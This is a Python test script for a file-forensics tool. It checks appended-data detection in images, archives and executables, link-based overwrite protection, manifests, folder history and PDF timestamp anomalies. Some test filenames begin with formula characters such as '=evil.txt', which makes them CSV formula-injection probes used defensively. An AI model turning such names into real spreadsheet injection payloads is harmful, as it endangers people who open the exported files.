    # 11e. styp 开头的 DASH/fMP4 分片识别
    _styp_box = _struct.pack(">I", 24) + b"styp" + b"msdh" + b"\x00\x00\x00\x00" + b"msdh" + b"msix"
    _moof_box = _struct.pack(">I", 8) + b"moof"
    _mdat_box = _struct.pack(">I", 8) + b"mdat"
    _dash = os.path.join(tmpdir, "dash_segment.mp4")
    with open(_dash, "wb") as f:
        f.write(_styp_box + _moof_box + _mdat_box)
    _dashrep = analyze_file(_dash)
    _dash_titles = titles(_dashrep)
    check(_dashrep.kind == "mp4" and _dashrep.verdict == "clean"
          and "MP4 分片片段" in _dash_titles and "缺少 moov 盒" not in _dash_titles
          and any(k == "分片品牌 (styp)" for k, _ in _dashrep.facts),
          "styp 开头的 DASH/fMP4 分片可识别且不误报缺少 moov",
          f"kind={_dashrep.kind} verdict={_dashrep.verdict} titles={_dash_titles} facts={_dashrep.facts}")
    # 12. 符号链接输出不得绕过覆盖保护
    _orig_sl = os.path.join(tmpdir, "orig_sl.png")
    _link_sl = os.path.join(tmpdir, "out_sl.png")
    shutil.copyfile(os.path.join(SAMPLES, "clean.png"), _orig_sl)
    with open(_orig_sl, "rb") as f:
        _before_sl = f.read()
    _has_sl = False
    try:
        os.symlink(_orig_sl, _link_sl)
        _has_sl = True
    except Exception:
        pass
    if _has_sl:
        cp = run("--heatmap", _link_sl, _orig_sl)
        with open(_orig_sl, "rb") as f:
            _after_sl = f.read()
        check(cp.returncode == 3 and _before_sl == _after_sl, "CLI 符号链接输出不能覆盖输入图片", f"rc={cp.returncode}")
    else:
        check(True, "当前环境不支持符号链接，跳过符号链接覆盖检查")
    # 13. 硬链接输出同样不得覆盖输入文件
    _orig_hl = os.path.join(tmpdir, "orig_hl.png")
    _link_hl = os.path.join(tmpdir, "out_hl.png")
    shutil.copyfile(os.path.join(SAMPLES, "clean.png"), _orig_hl)
    with open(_orig_hl, "rb") as f:
        _before_hl = f.read()
    _has_hl = False
    try:
        os.link(_orig_hl, _link_hl)
        _has_hl = True
    except Exception:
        pass
    if _has_hl:
        cp = run("--heatmap", _link_hl, _orig_hl)
        with open(_orig_hl, "rb") as f:
            _after_hl = f.read()
        check(cp.returncode == 3 and _before_hl == _after_hl, "CLI 硬链接输出不能覆盖输入图片", f"rc={cp.returncode}")
    else:
        check(True, "当前环境不支持硬链接，跳过硬链接覆盖检查")

    # 14. JPEG 后拼接完整 JPEG 不得漏检（不能只找全文最后一个 FFD9）
    with open(os.path.join(SAMPLES, "clean.jpg"), "rb") as _jf:
        _jraw = _jf.read()
    _jjp = os.path.join(tmpdir, "jpeg_plus_jpeg.jpg")
    with open(_jjp, "wb") as _jf:
        _jf.write(_jraw + _jraw)
    _jjrep = analyze_file(_jjp)
    check(_jjrep.verdict == "warn" and any("JPEG 结尾之后附加了" in x.title for x in _jjrep.findings)
          and any("另一张 JPEG 图片" in (x.detail or "") for x in _jjrep.findings),
          "JPEG 末尾拼接另一张完整 JPEG 仍能检出附加数据",
          f"verdict={_jjrep.verdict} titles={titles(_jjrep)}")
    # 14b. 多扫描 progressive JPEG 不应被误判为缺少结束标记
    _prog = os.path.join(tmpdir, "progressive.jpg")
    _TImage.new("RGB", (48, 32), (120, 80, 40)).save(_prog, "JPEG", progressive=True)
    _progrep = analyze_file(_prog)
    check(_progrep.kind == "jpeg" and "JPEG 缺少结束标记" not in titles(_progrep) and _progrep.verdict == "clean",
          "多扫描 progressive JPEG 正常识别且不误报缺少结束标记",
          f"verdict={_progrep.verdict} titles={titles(_progrep)}")
    # 15. PNG 缺少 IEND 不得再报“全部数据块 CRC 校验通过”
    _no_iend = os.path.join(tmpdir, "no_iend.png")
    with open(_no_iend, "wb") as _f:
        _f.write(_base_png[:-12])
    _nirep = analyze_file(_no_iend)
    _ni_titles = titles(_nirep)
    check(_nirep.verdict == "danger" and "PNG 缺少结束块 IEND" in _ni_titles
          and "PNG 全部数据块 CRC 校验通过" not in _ni_titles,
          "PNG 缺少 IEND 时提示缺少结束块且不误报全部 CRC 通过",
          f"verdict={_nirep.verdict} titles={_ni_titles}")
    # 15b. PNG 数据块截断时不得把截断块残余误报成“末尾附加数据”
    _cut_chunk = os.path.join(tmpdir, "cut_chunk.png")
    with open(_cut_chunk, "wb") as _f:
        _f.write(_base_png[:-20])
    _ccrep = analyze_file(_cut_chunk)
    _cc_titles = titles(_ccrep)
    check("PNG 数据块被截断" in _cc_titles and "PNG 末尾附加了" not in _cc_titles,
          "PNG 数据块中间截断时不误报末尾附加数据",
          f"verdict={_ccrep.verdict} titles={_cc_titles}")
    # 16. ZIP 后拼接第二个完整 ZIP 不得漏检，也不得被误报为结构损坏
    _z1 = os.path.join(tmpdir, "zcat1.zip")
    _z2 = os.path.join(tmpdir, "zcat2.zip")
    with _zipfile.ZipFile(_z1, "w", _zipfile.ZIP_DEFLATED) as _zf:
        _zf.writestr("first.txt", "first archive payload\n")
    with _zipfile.ZipFile(_z2, "w", _zipfile.ZIP_DEFLATED) as _zf:
        _zf.writestr("second.txt", "second archive payload\n")
    _zcat = os.path.join(tmpdir, "zip_plus_zip.zip")
    with open(_zcat, "wb") as _f:
        _f.write(open(_z1, "rb").read() + open(_z2, "rb").read())
    _zcrep = analyze_file(_zcat)
    _zc_titles = titles(_zcrep)
    check(_zcrep.verdict == "warn" and "压缩包末尾附加了" in _zc_titles and "ZIP 结构损坏" not in _zc_titles
          and any(k == "压缩包条目数" and v == "1" for k, v in _zcrep.facts),
          "ZIP 后拼接第二个完整 ZIP 被检出为末尾附加且仍解析首个压缩包",
          f"verdict={_zcrep.verdict} facts={_zcrep.facts} titles={_zc_titles}")
    # 16b. ZIP 末尾垃圾中包含 PK\x05\x06 签名时不得误报整个 ZIP 结构损坏
    _zfake = os.path.join(tmpdir, "zip_fake_eocd_tail.zip")
    with open(_zfake, "wb") as _f:
        _f.write(open(_z1, "rb").read() + b"junkPK\x05\x06" + b"X" * 30)
    _zfrep = analyze_file(_zfake)
    _zf_titles = titles(_zfrep)
    check(_zfrep.verdict == "warn" and "压缩包末尾附加了" in _zf_titles and "ZIP 结构损坏" not in _zf_titles,
          "ZIP 末尾垃圾含 EOCD 签名时仍能正常解析并检出附加数据",
          f"verdict={_zfrep.verdict} titles={_zf_titles}")
    # 17. ZIP 内置 .js 脚本应归入可执行/脚本类文件提示
    _zjs = os.path.join(tmpdir, "zip_with_js.zip")
    with _zipfile.ZipFile(_zjs, "w", _zipfile.ZIP_DEFLATED) as _zf:
        _zf.writestr("invoice.js", "var x = 1;\n")
    _zjsrep = analyze_file(_zjs)
    check(any("压缩包内含" in x.title and "可执行/脚本类文件" in x.title for x in _zjsrep.findings)
          and any("invoice.js" in (x.detail or "") for x in _zjsrep.findings),
          "ZIP 内的 .js 脚本被识别为可执行/脚本类文件",
          f"titles={titles(_zjsrep)}")
    # 18. 纯文本中出现 %PDF- 字样不得被误判为 PDF
    _notep = os.path.join(tmpdir, "pdf_word_note.txt")
    with open(_notep, "w", encoding="utf-8") as _f:
        _f.write("This plain text note mentions a literal %PDF-1.7 marker.\n")
    _noterep = analyze_file(_notep)
    check(_noterep.kind == "text" and _noterep.verdict == "clean" and "文件头缺少 %PDF- 标识" not in titles(_noterep),
          "文本文件中出现 %PDF- 字样不被误判为 PDF",
          f"kind={_noterep.kind} verdict={_noterep.verdict} titles={titles(_noterep)}")
    # 18b. .pdf 扩展名且头部带垃圾的 PDF 仍按 PDF 检测并提示头部缺少标准标识
    _prefpdf = os.path.join(tmpdir, "prefixed.pdf")
    with open(_prefpdf, "wb") as _f:
        _f.write(b"leading junk text\n%PDF-1.4\n%%EOF\n")
    _prefrep = analyze_file(_prefpdf)
    check(_prefrep.kind == "pdf" and "文件头缺少 %PDF- 标识" in titles(_prefrep),
          ".pdf 扩展名且 %PDF- 不在首字节时仍按 PDF 检测",
          f"kind={_prefrep.kind} titles={titles(_prefrep)}")
    # 19. 畸形 PE：可选头截断时优雅给出危险结论，不落入“深度检测过程出错”
    try:
        sys.path.insert(0, HERE)
        from make_samples import build_mini_pe as _build_mini_pe
        _synpe = _build_mini_pe()
        _eoff = _struct.unpack_from("<I", _synpe, 0x3C)[0]
        _cutpe = os.path.join(tmpdir, "pe_opt_truncated.exe")
        with open(_cutpe, "wb") as _f:
            _f.write(_synpe[:_eoff + 4 + 20 + 8])
        _cutrep = analyze_file(_cutpe)
        _ctitles = titles(_cutrep)
        check(_cutrep.kind == "pe" and _cutrep.verdict == "danger" and "PE 头缺失或损坏" in _ctitles
              and "深度检测过程出错" not in _ctitles,
              "PE 可选头被截断时给出明确危险结论而非内部异常",
              f"kind={_cutrep.kind} verdict={_cutrep.verdict} titles={_ctitles}")
        # 20. Authenticode 证书表不应被误判为节区后的附加数据
        _certpe = bytearray(_synpe)
        _coff2 = _eoff + 4
        _opt2 = _coff2 + 20
        _magic2 = _struct.unpack_from("<H", _certpe, _opt2)[0]
        _ddir = _opt2 + (112 if _magic2 == 523 else 96) + 32
        _cert_at = (len(_certpe) + 7) // 8 * 8
        _struct.pack_into("<II", _certpe, _ddir, _cert_at, 32)
        _certpe.extend(b"\x00" * (_cert_at - len(_certpe)) + b"C" * 32)
        _certp = os.path.join(tmpdir, "pe_cert_table.exe")
        with open(_certp, "wb") as _f:
            _f.write(_certpe)
        _certrep = analyze_file(_certp)
        _cert_titles = titles(_certrep)
        check(any(k == "数字证书表" for k, _ in _certrep.facts)
              and not any("文件末尾" in t for t in _cert_titles)
              and not any(k == "附加数据大小" for k, _ in _certrep.facts),
              "PE 数字证书表不被误报为节区后的末尾附加数据",
              f"verdict={_certrep.verdict} facts={_certrep.facts} titles={_cert_titles}")
    except Exception as _e:
        check(False, "PE 畸形可选头/证书表回归", f"{type(_e).__name__}: {_e}")
    # 21. MP4 大文件截断读取（limited）时不得把读取边界残余误报为末尾附加数据
    from filetruth import video_check as _vcheck
    _vok = open(os.path.join(SAMPLES, "video_ok.mp4"), "rb").read()
    _vlim = _Report(path="large_cut.mp4")
    _vlim.size = len(_vok) + 10000000
    _vcheck.analyze_mp4(_vlim, _vok + b"\x00\x00\x00\x00")
    check(not any("末尾附加了" in x.title for x in _vlim.findings),
          "MP4 大文件仅读前缀时边界残余不误报末尾附加数据", titles(_vlim))
    _vreal = _Report(path="small_tail.mp4")
    _vreal.size = len(_vok) + 4
    _vcheck.analyze_mp4(_vreal, _vok + b"\x00\x00\x00\x00")
    check(any("末尾附加了" in x.title for x in _vreal.findings),
          "MP4 小文件真实尾部残余仍报末尾附加数据", titles(_vreal))
    # 22. 首次启动使用 --lang 时不得弹出语言选择并覆盖临时语言
    import filetruth.__main__ as _ftmain
    from filetruth import i18n as _i18n
    import filetruth.gui as _guimod
    _old_cfg = os.environ.get("FILETRUTH_CONFIG_DIR")
    _old_lenv = os.environ.get("FILETRUTH_LANG")
    _old_cur = _i18n._current
    _old_argv = list(sys.argv)
    _old_choose = _i18n.ask_language_choice
    _old_guimain = _guimod.main
    try:
        _cfg_lang = os.path.join(tmpdir, "cfg_lang_override")
        os.environ["FILETRUTH_CONFIG_DIR"] = _cfg_lang
        os.environ.pop("FILETRUTH_LANG", None)
        _i18n._current = None
        _seen = {}
        def _fake_choose():
            _seen["chooser"] = True
            return "en"
        def _fake_gui(paths=None):
            _seen["gui"] = True
            return 0
        _i18n.ask_language_choice = _fake_choose
        _guimod.main = _fake_gui
        sys.argv = ["filetruth", "--lang", "ja"]
        _lrc = _ftmain.run()
        check(_lrc == 0 and _seen.get("gui") and not _seen.get("chooser") and _i18n.get_language() == "ja"
              and not os.path.exists(os.path.join(_cfg_lang, "config.json")),
              "首次启动 --lang 不弹选择框且不写配置覆盖临时语言",
              f"rc={_lrc} seen={_seen} lang={_i18n.get_language()}")
    finally:
        sys.argv = _old_argv
        _i18n.ask_language_choice = _old_choose
        _guimod.main = _old_guimain
        _i18n._current = _old_cur
        if _old_cfg is None:
            os.environ.pop("FILETRUTH_CONFIG_DIR", None)
        else:
            os.environ["FILETRUTH_CONFIG_DIR"] = _old_cfg
        if _old_lenv is None:
            os.environ.pop("FILETRUTH_LANG", None)
        else:
            os.environ["FILETRUTH_LANG"] = _old_lenv

    print("== 文件夹 A/B 对比用例 ==")
    from filetruth import tree_compare
    import time as _time
    ta = os.path.join(tmpdir, "tree_a")
    tb = os.path.join(tmpdir, "tree_b")
    os.makedirs(os.path.join(ta, "sub"))
    os.makedirs(os.path.join(tb, "sub"))
    for d in (ta, tb):
        os.makedirs(os.path.join(d, "sub"), exist_ok=True)
    def wr(p, text):
        with open(p, "w", encoding="utf-8") as f:
            f.write(text)
    wr(os.path.join(ta, "same.txt"), "same content\n")
    wr(os.path.join(tb, "same.txt"), "same content\n")
    wr(os.path.join(ta, "modified.txt"), "hello old\n")
    wr(os.path.join(tb, "modified.txt"), "hello new longer\n")
    wr(os.path.join(ta, "only_a.txt"), "only in a\n")
    wr(os.path.join(tb, "only_b.txt"), "only in b\n")
    wr(os.path.join(ta, "sub", "timeonly.txt"), "same time test\n")
    wr(os.path.join(tb, "sub", "timeonly.txt"), "same time test\n")
    now = _time.time()
    os.utime(os.path.join(ta, "same.txt"), (now - 100.5, now - 100.5))
    os.utime(os.path.join(tb, "same.txt"), (now - 100.5, now - 100.5))
    os.utime(os.path.join(ta, "sub", "timeonly.txt"), (now - 200, now - 200))
    os.utime(os.path.join(tb, "sub", "timeonly.txt"), (now + 200, now + 200))
    tres = tree_compare.compare_trees(ta, tb)
    tsum = tres["summary"]
    check(tsum == {"same": 1, "modified": 1, "meta_only": 1, "only_a": 1, "only_b": 1},
          "文件夹对比统计（相同/内容改/仅时间/仅A/仅B）", str(tsum))
    st_by_rel = {e["rel"]: e for e in tres["entries"]}
    check(st_by_rel["modified.txt"]["status"] == "modified" and st_by_rel["modified.txt"]["first_diff"] is not None and st_by_rel["modified.txt"]["diff_bytes"] > 0,
          "内容变化文件含首个差异偏移与差异字节数", str(st_by_rel.get("modified.txt")))
    check(st_by_rel["sub/timeonly.txt"]["status"] == "meta_only", "仅修改时间变化的文件单独标出")
    ttxt = tree_compare.render_tree_compare(tres)
    check("内容已改" in ttxt and "仅 A 有" in ttxt and "仅 B 有" in ttxt and "仅时间变化" in ttxt, "文件夹对比文本输出含各类状态")
    tree_html = os.path.join(tmpdir, "tree.html")
    tree_compare.export_tree_compare_html(tres, tree_html)
    with open(tree_html, encoding="utf-8") as f:
        th = f.read()
    check("modified.txt" in th and "only_a.txt" in th and "only_b.txt" in th and 'lang="zh-CN"' in th, "文件夹对比 HTML 报告导出")
    cli_tree_html = os.path.join(tmpdir, "cli_tree.html")
    cp = run("--compare-tree", ta, tb, "--tree-html", cli_tree_html)
    tout = cp.stdout.decode("utf-8", "replace")
    check(cp.returncode == 0 and "内容已改 1" in tout and "仅 A 有 1" in tout and "仅 B 有 1" in tout and os.path.isfile(cli_tree_html),
          "CLI --compare-tree --tree-html 可用", f"rc={cp.returncode} out={tout[:200]!r} err={cp.stderr[:200]!r}")
    cp = run("--compare-tree", os.path.join(tmpdir, "not_a_dir"), tb)
    check(cp.returncode == 3, "CLI --compare-tree 路径不存在 -> rc 3", f"rc={cp.returncode}")

    print("== 本地文件历史台账用例 ==")
    from filetruth import history as hist_mod
    cfg_hist = os.path.join(tmpdir, "cfg_hist")
    env_hist = dict(env)
    env_hist["FILETRUTH_CONFIG_DIR"] = cfg_hist
    def run_h(*args):
        return subprocess.run([PY, "-m", "filetruth", *args], cwd=ROOT, capture_output=True, env=env_hist, timeout=120)
    hroot = os.path.join(tmpdir, "hist_root")
    os.makedirs(hroot)
    wr(os.path.join(hroot, "doc.txt"), "version one\n")
    shutil.copyfile(os.path.join(SAMPLES, "clean.png"), os.path.join(hroot, "pic.png"))
    wr(os.path.join(hroot, "old_only.txt"), "to be removed\n")
    cp = run_h("--history", "record", "--history-dir", hroot)
    check(cp.returncode == 0 and "已记录快照 #1" in cp.stdout.decode("utf-8", "replace") and "3 个文件" in cp.stdout.decode("utf-8", "replace"),
          "CLI --history record 首次快照", f"rc={cp.returncode} out={cp.stdout[:200]!r} err={cp.stderr[:200]!r}")
    check(os.path.isfile(os.path.join(cfg_hist, "history.db")), "历史台账数据库位于配置目录（不污染项目目录）")
    wr(os.path.join(hroot, "doc.txt"), "version two changed\n")
    shutil.copyfile(os.path.join(SAMPLES, "splice_screenshot.png"), os.path.join(hroot, "pic.png"))
    wr(os.path.join(hroot, "new.txt"), "new file\n")
    os.remove(os.path.join(hroot, "old_only.txt"))
    cp = run_h("--history", "diff", "--history-dir", hroot)
    hout = cp.stdout.decode("utf-8", "replace")
    check(cp.returncode == 0 and "内容已改 2" in hout and "新增 1" in hout and "删除 1" in hout and "未变化 0" in hout,
          "CLI --history diff 检出新增/删除/修改", f"rc={cp.returncode} out={hout[:400]!r} err={cp.stderr[:200]!r}")
    check("doc.txt" in hout and "pic.png" in hout and "new.txt" in hout and "old_only.txt" in hout and "变化字段: " in hout,
          "历史对比列出变化文件与变化字段", hout[:500])
    check("结论 未见异常 -> 存在可疑痕迹" in hout, "历史对比记录图片判定结论变化", hout[:600])
    cp = run_h("--history", "list")
    lout = cp.stdout.decode("utf-8", "replace")
    check(cp.returncode == 0 and "#1" in lout and hroot in lout, "CLI --history list 文本列出快照", lout[:200])
    cp = run_h("--history", "list", "--json")
    ljson_ok = False
    try:
        larr = json.loads(cp.stdout.decode("utf-8"))
        ljson_ok = isinstance(larr, list) and len(larr) == 1 and larr[0]["id"] == 1 and larr[0]["file_count"] == 3
    except Exception:
        pass
    check(ljson_ok, "CLI --history list --json 可解析", cp.stdout[:200])
    cp = run_h("--history", "record", "--history-dir", hroot)
    check(cp.returncode == 0 and "已记录快照 #2" in cp.stdout.decode("utf-8", "replace"), "CLI --history record 第二次快照")
    cp = run_h("--history", "diff", "--history-dir", hroot)
    hout2 = cp.stdout.decode("utf-8", "replace")
    check("未变化 3" in hout2 and "内容已改 0" in hout2 and "新增 0" in hout2, "无变化时历史对比全部未变化", hout2[:300])
    no_hist = os.path.join(tmpdir, "no_hist_dir")
    os.makedirs(no_hist)
    cp = run_h("--history", "diff", "--history-dir", no_hist)
    check(cp.returncode == 3 and "还没有历史快照" in cp.stderr.decode("utf-8", "replace"), "无历史快照的文件夹 diff -> rc 3", f"rc={cp.returncode} err={cp.stderr[:200]!r}")
    # 独立数据库路径 API 直接验证
    db2 = os.path.join(tmpdir, "hist_direct.db")
    hroot2 = os.path.join(tmpdir, "hist_root2")
    os.makedirs(hroot2)
    wr(os.path.join(hroot2, "a.txt"), "a\n")
    info = hist_mod.record_scan(hroot2, db_path=db2, workers=1)
    scans2 = hist_mod.list_scans(db_path=db2)
    check(info["id"] == 1 and len(scans2) == 1 and hist_mod.diff_latest(hroot2, db_path=db2)["summary"]["same"] == 1,
          "history API：record_scan/list_scans/diff_latest 指定 db_path", str(info))

    print("== 校验清单生成 / 时间线 / 证据包 / 线索图 / 高风险文件 / 视频帧 ==")
    import re as _re
    import zipfile as _zipfile
    from filetruth import batch as _batch
    from filetruth import case as _case
    from filetruth import screenshot_check as _shot
    from filetruth import timeline as _timeline
    from filetruth import video_frames as _vf
    from filetruth import magic as _magic
    from PIL import Image as _Image, PngImagePlugin as _PngInfo

    # --- 一键生成校验清单 ---
    mdir = os.path.join(tmpdir, "manifest_dir")
    os.makedirs(os.path.join(mdir, "sub"))
    shutil.copyfile(os.path.join(SAMPLES, "clean.png"), os.path.join(mdir, "a.png"))
    wr(os.path.join(mdir, "sub", "中文 文件.txt"), "hello manifest\n")
    msum = os.path.join(mdir, "SHA256SUMS.txt")
    minfo = _batch.make_manifest(mdir, msum, "sha256sum")
    check(minfo["count"] == 2 and minfo["format"] == "sha256sum" and os.path.isfile(msum),
          "make_manifest 生成 sha256sum 清单并排除输出自身", str(minfo))
    with open(msum, encoding="utf-8") as _f:
        mlines = _f.readlines()
    check(len(mlines) == 2 and all(_re.match(r"^[0-9a-f]{64}  ", ln) for ln in mlines) and any("sub/中文 文件.txt" in ln for ln in mlines),
          "sha256sum 清单格式为“哈希 + 两空格 + 相对路径”", str(mlines))
    mload = _batch.load_manifest(msum)
    vsum = _batch.verify_manifest(msum)
    check(len(mload) == 2 and vsum["summary"]["ok"] == 2 and vsum["summary"]["mismatch"] == 0,
          "生成的 sha256sum 清单可被 load_manifest / verify_manifest 校验通过", str(vsum["summary"]))
    minfo_again = _batch.make_manifest(mdir, msum, "sha256sum")
    check(minfo_again["count"] == 2 and os.path.isfile(msum),
          "make_manifest 覆盖自身旧清单仍正常生成且不把旧清单算入", str(minfo_again))
    mdir2 = os.path.join(tmpdir, "manifest_dir2")
    os.makedirs(os.path.join(mdir2, "sub"))
    shutil.copyfile(os.path.join(SAMPLES, "clean.png"), os.path.join(mdir2, "a.png"))
    wr(os.path.join(mdir2, "sub", "data.txt"), "csv manifest data\n")
    mcsv = os.path.join(tmpdir, "manifest_outside.csv")
    cinfo = _batch.make_manifest(mdir2, mcsv, "csv")
    with open(mcsv, encoding="utf-8-sig", newline="") as _f:
        import csv as _csv
        crows = list(_csv.reader(_f))
    check(cinfo["count"] == 2 and crows[0] == ["path", "size", "md5", "sha1", "sha256", "kind", "verdict"] and len(crows) == 3,
          "make_manifest 生成 CSV 清单含完整列", str(crows[:2]))
    check(len(crows[1][4]) == 64 and len(crows[1][2]) == 32 and len(crows[1][3]) == 40,
          "CSV 清单包含 MD5/SHA1/SHA256 与大小", str(crows[1]))
    csvload = _batch.load_manifest(mcsv)
    vcsv = _batch.verify_manifest(mcsv, base_dir=mdir2)
    check(len(csvload) == 2 and vcsv["summary"]["ok"] == 2 and vcsv["summary"]["mismatch"] == 0,
          "CSV 清单可被 verify_manifest 按源目录校验", str(vcsv["summary"]))
    mdir_formula = os.path.join(tmpdir, "manifest_formula")
    os.makedirs(mdir_formula)
    wr(os.path.join(mdir_formula, "=evil.txt"), "formula-leading name\n")
    wr(os.path.join(mdir_formula, "'=note.txt"), "apostrophe+formula-leading name\n")
    mformula = os.path.join(tmpdir, "manifest_formula.csv")
    _batch.make_manifest(mdir_formula, mformula, "csv")
    vformula = _batch.verify_manifest(mformula, base_dir=mdir_formula)
    check(vformula["summary"]["ok"] == 2 and vformula["summary"]["mismatch"] == 0 and vformula["summary"]["missing"] == 0,
          "CSV 清单对公式起始字符及前导单引号文件名加保护后仍能还原并校验通过", str(vformula))
    mdir_special = os.path.join(tmpdir, "manifest_special")
    os.makedirs(mdir_special)
    special_names = [" lead.txt", "#hash.txt", "=evil.txt", "'=apos.txt", "+plus.txt", "-minus.txt", "@at.txt"]
    if os.name != "nt":
        special_names.append("*star.txt")
        special_names.append("back\\slash.txt")
        special_names.append("trail .txt")
    for nm in special_names:
        wr(os.path.join(mdir_special, nm), nm + " content\n")
    for fmt in ("sha256sum", "csv"):
        msp = os.path.join(tmpdir, "manifest_special_" + fmt + (".csv" if fmt == "csv" else ".txt"))
        _batch.make_manifest(mdir_special, msp, fmt)
        vsp = _batch.verify_manifest(msp, base_dir=mdir_special)
        check(vsp["summary"]["ok"] == len(special_names) and vsp["summary"]["missing"] == 0 and vsp["summary"]["mismatch"] == 0,
              f"清单特殊文件名（前导空格、# 开头、公式字符、* 开头）{fmt} 往返校验通过", str(vsp["summary"]))
    btarget = os.path.join(mdir_special, "bin_target.txt")
    wr(btarget, "binary marker target\n")
    bman = os.path.join(tmpdir, "manifest_bin.txt")
    with open(btarget, "rb") as _btf:
        _bt_bytes = _btf.read()
    with open(bman, "w", encoding="utf-8", newline="\n") as _bf:
        _bf.write(hashlib.sha256(_bt_bytes).hexdigest() + " *bin_target.txt\n")
    vb = _batch.verify_manifest(bman, base_dir=mdir_special)
    check(vb["summary"]["ok"] == 1 and vb["entries"] and vb["entries"][0]["name"] == "bin_target.txt",
          "GNU sha256sum 二进制标记行（hash *file）能正确去掉标记并校验", str(vb))
    cp = run("--make-manifest", mdir2, "-o", os.path.join(tmpdir, "cli_sums.txt"))
    cout = cp.stdout.decode("utf-8", "replace")
    check(cp.returncode == 0 and "校验清单已生成" in cout and os.path.isfile(os.path.join(tmpdir, "cli_sums.txt")),
          "CLI --make-manifest 生成清单", f"rc={cp.returncode} out={cout[:200]!r} err={cp.stderr[:200]!r}")
    cp = run("--make-manifest", mdir2, "-o", os.path.join(tmpdir, "cli_sums.csv"), "--manifest-format", "csv")
    check(cp.returncode == 0 and os.path.isfile(os.path.join(tmpdir, "cli_sums.csv")),
          "CLI --make-manifest --manifest-format csv", f"rc={cp.returncode} out={cp.stdout[:200]!r} err={cp.stderr[:200]!r}")
    cp = run("--make-manifest", os.path.join(tmpdir, "no_such_dir"), "-o", os.path.join(tmpdir, "x.txt"))
    check(cp.returncode == 3, "CLI --make-manifest 源路径不存在 -> rc 3", f"rc={cp.returncode}")
    cp = run("--make-manifest", mdir2)
    check(cp.returncode == 3, "CLI --make-manifest 缺少 -o -> rc 3", f"rc={cp.returncode}")
    one = os.path.join(tmpdir, "one.txt")
    wr(one, "original one\n")
    before_one = open(one, "rb").read()
    cp = run("--make-manifest", one, "-o", one)
    check(cp.returncode == 3 and open(one, "rb").read() == before_one, "CLI --make-manifest 输出与输入相同 -> rc 3 且不覆盖", f"rc={cp.returncode}")
    # 硬链接/符号链接输出不得绕过清单覆盖保护
    hl_dir = os.path.join(tmpdir, "manifest_hardlink_dir")
    os.makedirs(hl_dir)
    hl_important = os.path.join(hl_dir, "important.txt")
    wr(hl_important, "keep important content\n")
    hl_out = os.path.join(hl_dir, "out_link.txt")
    hl_ok = False
    try:
        os.link(hl_important, hl_out)
        hl_ok = True
    except Exception:
        pass
    if hl_ok:
        before_hl = open(hl_important, "rb").read()
        cp = run("--make-manifest", hl_dir, "-o", hl_out)
        check(cp.returncode == 3 and open(hl_important, "rb").read() == before_hl and open(hl_out, "rb").read() == before_hl,
              "CLI --make-manifest 输出为输入文件硬链接 -> rc 3 且不覆盖原文件", f"rc={cp.returncode} out={cp.stdout[:200]!r} err={cp.stderr[:200]!r}")
    else:
        check(True, "当前环境不支持硬链接，跳过清单硬链接覆盖检查")
    sl_dir = os.path.join(tmpdir, "manifest_symlink_dir")
    os.makedirs(sl_dir)
    sl_secret = os.path.join(sl_dir, "secret.txt")
    wr(sl_secret, "keep secret content\n")
    wr(os.path.join(sl_dir, "other.txt"), "other content\n")
    sl_out = os.path.join(sl_dir, "sums.txt")
    sl_ok = False
    try:
        os.symlink(sl_secret, sl_out)
        sl_ok = True
    except Exception:
        pass
    if sl_ok:
        before_sl = open(sl_secret, "rb").read()
        cp = run("--make-manifest", sl_dir, "-o", sl_out)
        check(cp.returncode == 3 and open(sl_secret, "rb").read() == before_sl,
              "CLI --make-manifest 输出为指向输入文件的符号链接 -> rc 3 且不覆盖", f"rc={cp.returncode} out={cp.stdout[:200]!r} err={cp.stderr[:200]!r}")
    else:
        check(True, "当前环境不支持符号链接，跳过清单符号链接覆盖检查")
    single_a = os.path.join(tmpdir, "manifest_single_a.txt")
    single_out = os.path.join(tmpdir, "manifest_single_out.txt")
    wr(single_a, "single file manifest input\n")
    single_ok = False
    try:
        os.link(single_a, single_out)
        single_ok = True
    except Exception:
        pass
    if single_ok:
        before_single = open(single_a, "rb").read()
        cp = run("--make-manifest", single_a, "-o", single_out)
        check(cp.returncode == 3 and open(single_a, "rb").read() == before_single,
              "CLI --make-manifest 单文件模式输出为输入硬链接 -> rc 3 且不覆盖", f"rc={cp.returncode} out={cp.stdout[:200]!r} err={cp.stderr[:200]!r}")
    else:
        check(True, "当前环境不支持硬链接，跳过单文件清单硬链接覆盖检查")

    # --- 文件时间线 ---
    tdir = os.path.join(tmpdir, "timeline_dir")
    os.makedirs(tdir)
    pdf_src = open(os.path.join(SAMPLES, "clean.pdf"), "rb").read()
    rev_pdf = os.path.join(tdir, "reversed.pdf")
    open(rev_pdf, "wb").write(pdf_src.replace(b"/ModDate (D:20240101100000)", b"/ModDate (D:20230101000000)"))
    rep = analyze_file(rev_pdf)
    at = [a["title"] for a in rep.timeline.get("anomalies", [])]
    check(rep.verdict == "warn" and "修改时间早于创建时间" in at and "修改时间早于创建时间" in titles(rep),
          "时间线：PDF ModDate 早于 CreationDate 判为可疑", f"verdict={rep.verdict} anomalies={at}")
    check(any(e["source"] == "PDF Info" and "创建" in e["label"] for e in rep.timeline["events"]) and any(e["source"] == "PDF Info" and "修改" in e["label"] for e in rep.timeline["events"]),
          "时间线：事件包含 PDF 创建与修改时间", str(rep.timeline["events"]))
    tz_pdf = os.path.join(tdir, "reversed_tz.pdf")
    open(tz_pdf, "wb").write(pdf_src.replace(b"/CreationDate (D:20240101100000)", b"/CreationDate (D:20240101100000+08'00')").replace(b"/ModDate (D:20240101100000)", b"/ModDate (D:20230101000000+08'00')"))
    rep = analyze_file(tz_pdf)
    tz_events = [e for e in rep.timeline.get("events", []) if e["source"] == "PDF Info"]
    check(rep.verdict == "warn" and len(tz_events) == 2 and all(isinstance(e.get("ts"), (int, float)) for e in tz_events)
          and any(a["title"] == "修改时间早于创建时间" for a in rep.timeline.get("anomalies", [])),
          "时间线：带 +08'00' 时区的 PDF 日期能解析并检出修改早于创建", str(tz_events))
    mixed_tz_pdf = os.path.join(tdir, "mixed_tz.pdf")
    open(mixed_tz_pdf, "wb").write(pdf_src.replace(b"/CreationDate (D:20240101100000)", b"/CreationDate (D:20240101100000+08'00')").replace(b"/ModDate (D:20240101100000)", b"/ModDate (D:20230101000000)"))
    rep = analyze_file(mixed_tz_pdf)
    mixed_events = [e for e in rep.timeline.get("events", []) if e["source"] == "PDF Info"]
    check(len(mixed_events) == 2 and any(a["title"] in ("修改时间早于创建时间", "Modified time is earlier than created time") for a in rep.timeline.get("anomalies", [])),
          "时间线：PDF 一个日期带时区、另一个不带时区时仍能比较并检出倒置", str(rep.timeline))
